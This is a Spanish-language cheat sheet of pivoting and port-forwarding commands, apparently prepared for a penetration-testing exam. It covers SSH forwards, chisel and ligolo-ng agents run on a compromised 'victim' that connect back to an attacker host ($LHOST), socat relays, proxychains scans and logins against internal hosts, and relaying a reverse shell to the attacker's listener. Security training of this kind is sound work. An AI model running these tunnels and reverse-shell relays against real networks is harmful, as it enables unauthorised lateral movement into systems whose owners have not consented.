# Comandos — Pivoting y Port Forwarding

> ⚠️ Examen: **no se puede pivotar con Metasploit.** Usa SSH, chisel, ligolo-ng o socat.
> Objetivo: desde un host comprometido (pivot), alcanzar una segunda red o un servicio que solo escucha en localhost.

## Detectar que hay más red

```bash
# Linux (en el pivot)
ip a; ip route; arp -a
ss -tlnp                         # servicios solo en 127.0.0.1
for i in $(seq 1 254); do ping -c1 -W1 10.10.20.$i | grep "bytes from"; done
# Windows
ipconfig /all & route print & arp -a
```

---

## SSH port forwarding (lo más fiable si tienes SSH)

```bash
# Local forward: expón un puerto interno en TU Kali
ssh -L 8000:127.0.0.1:3306 user@$IP        # 127.0.0.1:8000(Kali) → 3306 del pivot
ssh -L 8000:10.10.20.5:80 user@$IP          # alcanza un host de la red interna

# Remote forward: el pivot reenvía hacia tu Kali (p.ej. para un reverse shell)
ssh -R 4444:127.0.0.1:4444 user@$IP

# Dynamic (SOCKS proxy) → úsalo con proxychains
ssh -D 1080 user@$IP
```

## Chisel (cuando no hay SSH) — túnel sobre HTTP

```bash
# En Kali (servidor)
./chisel server -p 8000 --reverse
# En la víctima/pivot (cliente) → SOCKS inverso
./chisel client $LHOST:8000 R:socks
# Port forward puntual
./chisel client $LHOST:8000 R:9000:10.10.20.5:80
```

## Ligolo-ng (cómodo para redes enteras)

```bash
# Kali
sudo ip tuntap add user $USER mode tun ligolo; sudo ip link set ligolo up
./proxy -selfcert
# Víctima (agent)
./agent -connect $LHOST:11601 -ignore-cert
# En la consola de ligolo: session → start_tunnel
sudo ip route add 10.10.20.0/24 dev ligolo
# Ahora accedes a 10.10.20.0/24 directamente desde Kali
```

## socat (relay simple)

```bash
# En el pivot: reenvía su :1234 al host interno :80
socat TCP-LISTEN:1234,fork TCP:10.10.20.5:80
```

---

## proxychains (usar herramientas de Kali a través del túnel)

```bash
# /etc/proxychains4.conf → al final:
#   socks5 127.0.0.1 1080        (coincide con ssh -D o chisel R:socks)
proxychains nmap -sT -Pn -p 80,445,3389 10.10.20.5
proxychains nxc smb 10.10.20.5 -u user -p pass
proxychains xfreerdp /u:user /p:pass /v:10.10.20.5 /cert:ignore
```
> Con proxychains usa escaneos **TCP connect** (`-sT`) y `-Pn`; el SYN scan no pasa por SOCKS.

## Reverse shell desde la red interna

Si el host interno no te alcanza directamente, encadena un `remote forward` o un relay en el pivot para que el reverse shell llegue a tu listener.

```bash
# Ejemplo con ligolo: añade un "listener" en el agent que reenvíe 4444→Kali:4444
# Ejemplo con chisel: ./chisel client $LHOST:8000 R:4444:127.0.0.1:4444
```
